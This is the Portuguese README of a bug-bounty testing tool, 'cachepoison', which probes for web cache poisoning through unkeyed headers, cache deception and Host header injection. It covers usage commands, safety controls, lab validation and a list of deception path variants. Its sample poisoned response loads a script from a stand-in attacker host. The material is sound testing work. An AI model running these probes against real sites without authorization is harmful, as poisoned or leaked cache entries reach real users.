# cachepoison — o cabeçalho que eu controlo entra na resposta, e a resposta fica guardada

Três defeitos da mesma família, na mesma ferramenta: **envenenamento de cache por
entrada não-chaveada**, **cache deception** e **Host header injection**. O que os
une é a borda e a origem discordarem sobre o que identifica aquela resposta —
uma guarda, a outra decide o conteúdo, e ninguém combinou a chave.

```bash
# o caminho comum: prova o cache, varre o catálogo, tenta cloaking
cachepoison -u https://alvo.com/ -rate 10 -reads 3 -v

# só a varredura de cabeçalho, pregada num nó de borda, com catálogo próprio
cachepoison -u https://alvo.com/pt/home -mode headers -pin 104.18.7.21 \
    -hdrs listas/unkeyed.txt -json | jq -c 'select(.kind=="unkeyed" and .persistiu==true)'

# cache deception: exige o cookie E a marca do PRÓPRIO testador
cachepoison -u https://alvo.com/conta/perfil -mode deception \
    -b 'sess=eyJ1IjoxfQ...' -marca 'contact@devpessoal.com' -reads 5

# Host header injection com prova fora de banda e UM reset
cachepoison -u https://alvo.com/ -mode host -raw -oob http://10.8.0.7:8000 \
    -ooblog ./oob-logs -reset /account/password/forgot \
    -conta contact+cp1@devpessoal.com -wait 180s
```

## A prova

Uma string `hcp-<12 hex>` sorteada nesta execução volta numa leitura **LIMPA** —
conexão TCP nova, TLS novo, zero cookies, **nenhum** dos cabeçalhos injetados —
acompanhada de **X-Cache: HIT** e **Age**. A foto do *antes* (mesma URL, outro
buster, lida antes da injeção) veio sem o nonce.

O alvo não tinha como produzir aquela string. Ele a devolveu porque a **guardou**.

```
[HIGH] cache envenenado por entrada não-chaveada: X-HTTP-Method-Override
  o nonce hcp-b667f3b9598e, mandado UMA vez em X-HTTP-Method-Override, voltou
  em 3 de 3 leituras limpas em 127.0.0.1, com X-Cache: HIT (último token) e
  Age 0. A foto do antes (a mesma URL com OUTRO buster, lida antes da
  injeção) veio SEM o nonce. O alvo não tinha como produzir essa string:
  ele a devolveu porque a guardou. Intervalo entre a injeção e a leitura:
  199 ms.
```

Status code não é prova. `500` não é achado. Reflexão **não é** envenenamento — e
sai marcada como `info` com a frase escrita por extenso, porque é o erro que mais
enche fila de triagem nesta classe:

Saída literal contra a borda que **chaveia** o cabeçalho sem declarar `Vary`
(porta 8184 do laboratório) — o cabeçalho é refletido, a fase cara roda inteira,
e o veredito continua sendo "não é achado":

```
[INFO] X-Forwarded-Host é refletido, mas NÃO persiste
  o valor voltou em body na resposta à própria sonda, e sumiu nas 3 leituras
  limpas. ISTO NÃO É ACHADO: reflexão não é envenenamento — o que
  promove é persistência.
  alvo: http://127.0.0.1:8184/?hcp=76a9450b6d62
```

## O freio, que aqui é maior que nas outras ferramentas

Envenenar cache de produção **atinge usuário real**: quem recebe a resposta
guardada não pediu por ela e não sabe que participou do seu teste.

- **Toda sonda leva um cache-buster próprio** (`?hcp=<hex>`, ou `;hcp=<hex>` no
  caminho quando a query não entra na chave). A entrada envenenada só é
  alcançável por quem conhece aquele hex — ou seja, só por esta execução. Isso é
  estrutural, não é uma flag que se desliga por engano.
- A **única** requisição sem buster da execução inteira é a limpeza final: um GET
  simples, que não injeta nada, para conferir se algum nonce vazou para a URL
  canônica. Se vazou, sai `crit`, a execução **para** e os comandos de conferência
  e de purge vão no relatório.
- `-permitir-chave-real` existe (o programa pode ter autorizado por escrito), mas
  ela **imprime o risco por extenso** antes de qualquer sonda:
  ```
  *** RISCO ***
  -permitir-chave-real ATIVO: ... A entrada criada a partir daqui é alcançável por
  QUALQUER pessoa que peça a mesma URL — usuário real recebe a resposta que esta
  execução guardou. ...
  ```
- `-rate` tem **teto duro de 20 req/s**, e ele não é ajustado em silêncio.
- Toda execução termina dizendo **como expirar o que ela criou** — quantas
  entradas, qual a TTL declarada, qual a TTL medida, e a linha de purge (que é
  escrita na infraestrutura do alvo, logo é ação do dono do programa, não minha).

## Os quatro controles (regra 2 da casa: sem controle, a ferramenta para)

| controle | pergunta | o que acontece se falhar |
|---|---|---|
| 1. cache alcançável | há HIT numa conexão **nova** para a mesma URL, e o buster **separa** entradas? | varredura **suspensa** com o motivo impresso; sai `info`, não "seguro" |
| 2. eco de cabeçalho | um cabeçalho **que não existe** volta na resposta? | se volta, o oráculo mediria o eco: varredura suspensa |
| 3. entrada compartilhada | um parâmetro **sabidamente na chave** persiste noutra entrada? | se persiste, a medição seria cruzada: varredura suspensa |
| 4. limpeza final | algum nonce vazou para a URL **sem** buster? | `crit` imediato, execução para, comandos de purge no relatório |

O controle 1 tem um caso especial: em `-mode deception` ele é medido na **raiz do
site**, não na URL alvo. Uma página autenticada é `401 no-store` para quem não tem
cookie — medir cache nela sempre diria "não há cache", e a deception nunca seria
testada. A linha aparece no progresso.

## Os três falsos negativos desta classe, nomeados e medidos

**(a) O HIT só existe na mesma conexão.** Cache por processo/nó dá HIT no
keep-alive e nunca na conexão nova. A ferramenta faz o experimento explícito
(`duasNaMesmaConexao`) e, se for esse o caso, diz que **todo negativo desta
execução não vale nada** e manda usar `-pin <ip>`.

**(b) A entrada expira antes da leitura.** Medido de duas formas: pelo **Age**
(cresce quanto entre duas leituras separadas por 2 s?) e pelo **estado** (um HIT
que vira MISS é entrada morta). Quando a entrada morre em menos de 2 s, a
ferramenta avisa e passa a disparar **todas** as leituras limpas de uma vez:

```
aviso: a entrada de cache morreu em menos de 2s (HIT virou MISS, ou o Age caiu):
sem leitura imediata, todo negativo desta execução seria EXPIRAÇÃO, não ausência
de bug — as leituras limpas passam a sair todas de uma vez
```

E o relatório fecha com o intervalo medido, que é o que permite julgar o negativo:

```
  janela        : maior intervalo entre injeção e leitura limpa: 200 ms (TTL 60s;
                  Age cresceu 2 em 2s de intervalo).
                  Intervalo maior que a TTL faz o negativo virar expiração, não
                  ausência de bug
```

**(c) A sonda só testa a URL canônica, e o cache só guarda estático.** Esta a
ferramenta **não** resolve — ela testa a URL que você passou e mais nenhuma. O
relatório diz isso em toda execução, com ou sem achado:

```
  recurso       : só a URL passada em -u foi sondada. Se esta borda só guarda
                  ESTÁTICO (.js, .css, imagem), a execução não tocou no que ela
                  de fato guarda — repita contra um recurso estático do mesmo host
```

## Como isto foi validado

Laboratório `labs/lab-prog-cachepoison`: uma origem que monta link absoluto a
partir do `X-Forwarded-Host` (o defeito de aplicação) atrás de **quatro bordas**.
A origem é a **mesma** nas quatro — o que muda é a chave do cache.

| experimento | resultado medido |
|---|---|
| borda **vulnerável** (chave = método + URI), `-rate 20 -reads 3` | **6 achados**, 83 requisições em 6,1 s |
| … `X-Forwarded-Host` → `<script src>` | `crit`, nonce em **3 de 3** leituras limpas, `X-Cache: HIT`, contexto `script-src` |
| … `X-HTTP-Method-Override` e `Accept-Language` | `high`, **3 de 3**, intervalo injeção→leitura **199 ms** |
| … `fat-get` e `metodo-override` (corpo em GET) | `med`, **3 de 3** leituras da URL **base**, que não carrega o corpo |
| … `Host: 127.0.0.1:1337` | `high`, a porta guardada e servida a quem mandou o Host certo |
| borda **corrigida** (chave inclui Host + cabeçalhos repassados, `Vary` declarado, `no-store` obedecido, GET com corpo não é guardado) | **0 achados acima de `info`**; 3 `info` "está no Vary: é entrada CHAVEADA"; 71 requisições |
| borda que **chaveia e não declara `Vary`** (custom cache key sem anúncio) — o cabeçalho **continua sendo refletido** e a fase cara roda inteira | **0 achados acima de `info`**; 3 `info` "é refletido, mas NÃO persiste"; 83 requisições |
| deception na borda vulnerável (`/conta/perfil`, cookie e marca do testador) | **9 das 12 variantes originais** vazaram: `.css`, `.js`, `.avif`, `/x.css`, `/x.js`, `%2fx.css`, `%23x.css`, `%3fx.css`, `;x.css` — marca de 26 bytes em **3 de 3** leituras sem cookie |
| catálogo de deception ampliado p/ **19 variantes** com a matriz de "Gotta cache 'em all" (Doyhenard, DEF CON 32 / 2024) | +`%00`, `%0a`, `%0d`, `%09` (delimitadores codificados), `%5c` (barra invertida, IIS), `/static/..%2f` (confusão de diretório) e `%2f..%2findex.html` (match exato) — bytes fixados em `TestVariantesDeceptionNaoDecodificamOsBytes`; os 7 novos ainda não exercitados pelo lab local |
| deception na borda corrigida | **0 achados**; `-v` mostra `cacheavel=false` em cada variante |
| borda com **TTL forçada a 1 s** | a calibragem detectou "a entrada MORREU em menos de 2 s", ligou a leitura imediata e ainda assim achou os **6** — porque a leitura saiu 199 ms depois da injeção |
| a mesma entrada lida **2 s** depois, à mão | `X-Cache: MISS`, host de volta ao normal: é o negativo que seria mentira sem a medição |
| host inexistente, `-json` | `end` com `ok:false`, `err` preenchido, **exit 1** |
| porta fechada (`http://127.0.0.1:9/`), `-json` | idem: falha de **acesso** não vira "não há cache" |
| `--flag-que-nao-existe` | ajuda no **stderr**, **exit 2** |
| `-rate 50` | recusado com o motivo impresso, **exit 2** |
| `go test -race ./...` | **18 testes, PASS em 19,5 s** |
| `go vet ./...` | limpo |

Prova manual do envenenamento, com o `Age` crescendo entre duas leituras limpas
da entrada envenenada (a metade da prova que nenhum alvo fabrica sozinho):

```
--- injeção (1a requisição desta chave, com o cabeçalho):
Age: 0
X-Cache: MISS
--- leitura LIMPA (sem o cabeçalho), 4s depois:
Age: 4
X-Cache: HIT
<script src="//hcp-demo-4c22a32e.atacante.test/static/app.js"></script>
--- outra leitura limpa, +3s:
Age: 7
X-Cache: HIT
<script src="//hcp-demo-4c22a32e.atacante.test/static/app.js"></script>
```

O mesmo comando contra a borda **corrigida**, para ver o controle funcionando:

```
--- leitura LIMPA, 4s depois:
Age: 0
X-Cache: MISS
<script src="//127.0.0.1:8182/static/app.js"></script>
```

### Três defeitos que o laboratório encontrou na própria ferramenta

Ficam registrados porque explicam decisões do código:

1. **A foto do *antes* criava a entrada.** A confirmação lia a URL da sonda
   *antes* de injetar — e essa leitura populava a entrada com a resposta boa. A
   injeção seguinte virava HIT e nem chegava na origem. Contra qualquer borda que
   guarda no primeiro MISS (Varnish, nginx `proxy_cache`, CDN comum) isso é falso
   negativo de 100%. Medido: com o desenho antigo, `X-Forwarded-Host` **não** era
   denunciado contra o laboratório. Hoje a foto do antes vai numa entrada
   separada e a **requisição envenenada é a primeira daquela chave**.
2. **A estabilidade do corpo era medida contra o próprio cache.** Duas leituras da
   *mesma* entrada são idênticas por construção — inclusive quando a origem
   devolve um id novo a cada resposta. Resultado: 147 achados `med` numa execução
   só, um por cabeçalho. Hoje a estabilidade compara **duas entradas
   independentes** (dois MISS de busters diferentes), e a mesma execução dá 6.
3. **O buster de caminho saía da URL.** Em `/`, `;hcp=<hex>` era colado em
   `http://host` e caía **dentro da authority** — o dial iria para outro host.
   Hoje vira `/;hcp=<hex>`, e `TestComBusterNuncaSaiDoCaminho` confere host e
   caminho de todas as combinações.

## O que a ferramenta não faz

- **Não purga cache.** `PURGE`/`BAN` é escrita na infraestrutura do alvo. Ela
  imprime a linha e quem executa é o dono do programa.
- **Não conclui "é seguro".** Nenhum negativo dela significa ausência de defeito:
  significa que aquilo não foi provado naquela URL, naquele nó, naquela janela.
- **Não confirma execução de JavaScript.** Quando o nonce cai em `<script src>` ou
  `<base href>` ela cita o byte e o contexto; quem prova execução é o
  `xssprobe`/`navcap` sobre a MESMA URL com buster.
- **Não lê e-mail.** No `-mode host` com `-reset`, ela dispara **um** e-mail para a
  caixa que você passou em `-conta` e espera um hit no `oobcatch`. Sem hit, o
  resultado é **PENDENTE**, nunca negativo — o link do e-mail só é buscado quando
  alguém o abre, e abrir a caixa é passo humano.
- **Não varre o site.** Uma URL por execução (`-u`).
- **Não cobre nó de borda que ela não alcança.** Quando o nome resolve para vários
  IPs, o relatório diz quantos foram lidos; um negativo com 3 de 8 IPs é
  **parcial**, e o texto diz isso.
- **Não usa cookie de terceiro.** A deception exige o cookie e a marca do
  **próprio** testador; não há caminho no desenho para dado de outra pessoa.
- **Não testa variante crua sem `-raw`.** As que o `net/http` não monta (dois
  `Host:`, cabeçalho sem valor, URI absoluta, dobra de linha) são puladas e
  contadas no relatório.

## Limites conhecidos, medidos neste laboratório

- **Cobertura por IP não foi exercitada de verdade.** O laboratório roda em
  `127.0.0.1` e o nome resolve para **um** endereço. O caminho de múltiplos IPs
  (`-reads` distribuído, `-pin`, o "negativo PARCIAL" do relatório) está escrito e
  é exercido em teste unitário, mas **não** foi rodado contra um nome com vários
  nós de borda. Trate esse trecho como não demonstrado.
- **`-mode host` com `-oob` e `-reset` não foi rodado ponta a ponta.** O que foi
  demonstrado é a metade de reflexão (5 das 8 variantes contra o laboratório, todas
  `info`); a prova fora de banda exige um `oobcatch` alcançável pelo alvo, e o
  laboratório não tem saída para a internet.
- **`Vary: *`, `429/503` e `400/431` em massa** têm caminho de código e teste
  unitário, mas não foram provocados no laboratório.
- **A borda do laboratório é um proxy mínimo em Go**, não Varnish/nginx/CDN real.
  A forma dos cabeçalhos (`X-Cache`, `Age`, `Via`) é a de mercado, o
  comportamento de chave é o essencial — mas quirks de produto (request
  collapsing, `stale-while-revalidate`, normalização de query) não estão lá.

## Cuidado de escopo

O alvo desta ferramenta é produção de terceiro. Uma execução completa contra o
laboratório fez **83 requisições em 6 s** e deixou **até 56 entradas** guardadas
na borda — todas com buster próprio, todas expirando pela TTL do alvo. Em programa
de bug bounty: comece com `-mode cache` (só a calibragem, 5 requisições), confirme
que existe cache alcançável, e só então varra. E leia a seção *COMO EXPIRAR AS
ENTRADAS DESTA EXECUÇÃO* que sai no fim — ela é para ser usada, não para enfeitar.
